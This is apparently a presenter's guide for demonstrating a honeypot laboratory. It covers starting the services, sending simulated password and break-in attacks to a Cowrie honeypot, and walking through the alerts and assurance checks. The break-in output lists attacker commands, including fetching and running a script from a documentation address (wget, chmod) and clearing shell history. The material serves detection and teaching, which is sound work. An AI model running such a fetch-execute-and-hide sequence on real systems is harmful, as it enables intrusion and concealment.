# Demo guide

A demonstration of about 10 minutes on the running laboratory. It shows both halves of the project: **attack intelligence** (what did attackers do?) and **honeypot assurance** (can we trust the honeypots and the data?).

**Step 3 stores real events.** The attacks and their alerts stay in the database and count as operational, because only [old events](retention.md) can be deleted. Use only this laboratory and the invented passwords.

## The quick way

Double-click `demo.cmd` in the repository folder, or run `python infrastructure/demo/present.py`. It needs the laboratory to be [installed](setup.md#install), and does the following:

1. starts Docker Desktop and the laboratory if they are not running, and opens the website;
2. carries out what is requested on the website while its window is open, such as assessments and [starting or creating honeypots](honeypot-management.md), so no second terminal is needed;
3. shows a menu:
   - **1** sends the password attack;
   - **2** sends the break-in attack;
   - **3** runs the live tests: it lists the parts of the system, assesses every running honeypot and prints every check, the journey of a test event with its time, and a comparison of the honeypot's log with the database;
   - **4** opens the website;
   - **5** finishes, and asks before it stops the laboratory.

Expected: `Services: 9 of 9 running`, then the menu. Each honeypot added on the website counts two more, and a honeypot that was stopped there stays stopped. Choose **3** and expect 15 of 15 checks passed for each honeypot. Sign in on the website, and continue with [the demo](#the-demo). In steps 3 and 7, choose **1** and **2** in the menu instead of typing the commands. If an attack would belong to the previous alerts, the menu says how long to wait.

The rest of this page also works without it.

## Before the demo, by hand

Start Docker Desktop. Open PowerShell in the repository folder. All commands are run from there.

**1. Start the laboratory.** This is safe to repeat if it already runs.

```powershell
$env:COMPOSE_FILE = "infrastructure/compose.yaml;infrastructure/compose.dual.yaml"
docker compose up -d --no-deps --wait postgres rabbitmq
docker compose up -d --no-deps --wait backend-ingestion raw-event-worker web-api cowrie opencanary
docker compose up -d --no-deps --wait fluent-bit-ingestion fluent-bit-opencanary-ingestion
docker compose --profile "*" ps
```

Expected: the last command lists nine running services.

**2. Start the runner** in a second terminal in the same folder, and leave it open:

```powershell
python infrastructure/assurance/assess.py --watch
```

Expected: `Carrying out what is requested on the website. Press Ctrl+C to stop.`

**3. Sign in** at <http://127.0.0.1:3100>. An unused session ends after 30 minutes.

**4. Open Assurance** and select **Request assessment** for both honeypots. Expected after one to two minutes: both show 15 passed checks. If not, the page names the problem.

**5. Optional: create a backup** once both assessments have finished. Expected: a new folder in `hia-backups`, next to the repository.

```powershell
python infrastructure/backup/backup.py create
```

## The demo

| | Do | Expected result | Say |
| --- | --- | --- | --- |
| 1 | Open **Overview** | Activity of the last 7 days for both honeypots | Two different honeypots, Cowrie (SSH) and OpenCanary (web and FTP), in one place. The project's own tests are left out of these numbers |
| 2 | Open **Alerts**, then **Detection rules** | 30 rules in five categories, all switched on unless you changed that | A rule engine: every event is compared with every rule. The rules are explainable, can be switched on or off, and every version of their settings is kept |
| 3 | Choose **1** in the menu, or run the [first attack command](#the-attack-commands) in a third terminal | Six lines ending in `refused, as expected` | An attacker guesses passwords. The command sends 6 failed SSH logins to Cowrie, which is reachable only on its isolated network |
| 4 | Go back to **Alerts** and select **Refresh** | One new alert, **Repeated failed authentication**, with medium severity, within seconds | Honeypot, collector, queue, database and detection all worked |
| 5 | Open the alert | The title says that one address failed to log in 6 times. 5 evidence events are listed, because the fifth login raised the alert | "What was observed" holds facts, "What this may mean" holds interpretation |
| 6 | Open one evidence event, then **Show original record** | Times, honeypot, source and user name. The password is masked until the original record is shown | The original event is kept unchanged. Each view of it is logged |
| 7 | Wait a minute, then choose **2** in the menu, or run the second attack command. Refresh **Alerts** | Seven new alerts from seven rules, four of them with high severity | Now the attacker gets in, looks around, tries to fetch and start a program, and hides the traces. Cowrie only simulates a system, so nothing is really downloaded or run |
| 8 | Open **Download command**, then the evidence event | The command `wget http://192.0.2.1/tool.sh` | Each alert shows the exact event that raised it |
| 9 | Open **Events**, filter by the source IP of the alert, select **Timeline** | Only the events from that address | All filters work together. **Export CSV** saves exactly these events, with passwords masked |
| 10 | Open **Assurance** and select **Request assessment** for Cowrie | "Waiting for the assessment runner", then "Assessment is running", then "Assessment finished", usually in about a minute | The website only records the request. The runner on the host carries it out, so the website needs no control over Docker |
| 11 | Open **Full report** | 15 checks, all passed | Services, isolation, privileges, and one test event followed through every step. "Not assessed" is never shown as passed |
| 12 | Go back and select **Compare with previous** | The checks of both assessments side by side | It shows what changed since the last time |
| 13 | Open **Honeypots**, select **New honeypot**, choose **Web server**, enter a name and create it | "Waiting for the runner", then "Creating", then "Created" after about 40 seconds. The new honeypot is listed as running | Honeypots come from prepared templates, each in its own closed network. The website only asks; the runner decides what is run |
| 14 | Select **Stop**, then **Remove** on the new honeypot | Each asks first. The honeypot is then under **Removed honeypots** | Its events would stay. It is removed only after all of them were delivered |
| 15 | Open **Report**, choose 24 hours, **Print or save as PDF** | One document with the new alerts, counted by rule, and the state of both honeypots | Attack activity and assurance for one period |

Wait more than a minute before repeating the password attack, and more than 10 minutes before repeating the break-in. Activity that continues without a break belongs to the same alerts. After 20 failed logins within an hour, **Slow password guessing** raises an alert too. That is correct.

The attack waits up to a minute and a half if Cowrie has just been assessed. An assessment labels its client's address as test activity for 90 seconds, and Docker can give the attack the same address, so an earlier attack would count as a test and raise no alert. To avoid the pause, run the live tests first and show the website before the attack.

### The attack commands

```powershell
python infrastructure/demo/failed_logins.py
```

Expected:

```text
admin: refused, as expected
root: refused, as expected
oracle: refused, as expected
test: refused, as expected
backup: refused, as expected
postgres: refused, as expected
```

```powershell
python infrastructure/demo/break_in.py
```

Expected:

```text
Password guess: refused
Password guess: refused
Password guess: refused
Password guess: refused
Password guess: refused
Password guess: accepted, the attacker is in
Command sent:   uname -a
Command sent:   whoami
Command sent:   cat /proc/cpuinfo
Command sent:   wget http://192.0.2.1/tool.sh
Command sent:   chmod +x tool.sh
Command sent:   history -c
```

It raises these alerts: **Repeated failed authentication**, **Login accepted after failures**, **Login accepted**, **System information collected**, **Download command**, **Attempt to run a stored program** and **Attempt to remove traces**. The account is the public one of the laboratory, and the address is reserved for documentation.

## After the demo

With the menu, choose **5**. By hand, stop the runner with Ctrl+C. To stop the laboratory and keep all data, run this in the first terminal:

```powershell
docker compose --profile "*" stop
```

Never add `-v` to a Compose command, because it deletes the data.

## Likely questions

- **How fast is it?** At 10 events per second for 5 minutes, all 3,000 events were stored within 1.01 seconds. With 10,000 events, all measured requests finished within 2.52 seconds.
- **What if a part fails?** Each of the backend, queue, database and worker was stopped for 30 seconds while events arrived. Nothing was lost or stored twice. The first test did lose events, which led to a fix. See [validation](validation.md).
- **Can an attacker reach the database from a honeypot?** No connection from either honeypot succeeded in the tests, by name or address.
- **Does a passed assessment mean the honeypot is secure?** No. It covers only the listed checks, and the report says so.
- **Is this machine learning?** No. The rules are fixed and explainable, so every alert can be traced to its events. Machine learning is outside the scope of the requirements.
- **How long are events kept?** Forever, unless **Settings** says otherwise. Events that support an alert are never deleted automatically.
- **What is missing?** Experiments, and registering honeypots that run elsewhere. They are [future work](srs-checklist.md#future-work).

## If something goes wrong

| Problem | What to do |
| --- | --- |
| `no configuration file provided` | Run the `$env:COMPOSE_FILE` line again in this terminal |
| `Cowrie did not answer` | Start the laboratory again |
| No alert after an attack | Check the lines that the command printed, and that the rules are switched on under **Detection rules** |
| A request keeps waiting | The runner is not active. Start it again |
| Signed out | Sign in again. Filters in the address are kept |
| Anything else | [Problems](setup.md#problems) in the setup guide |
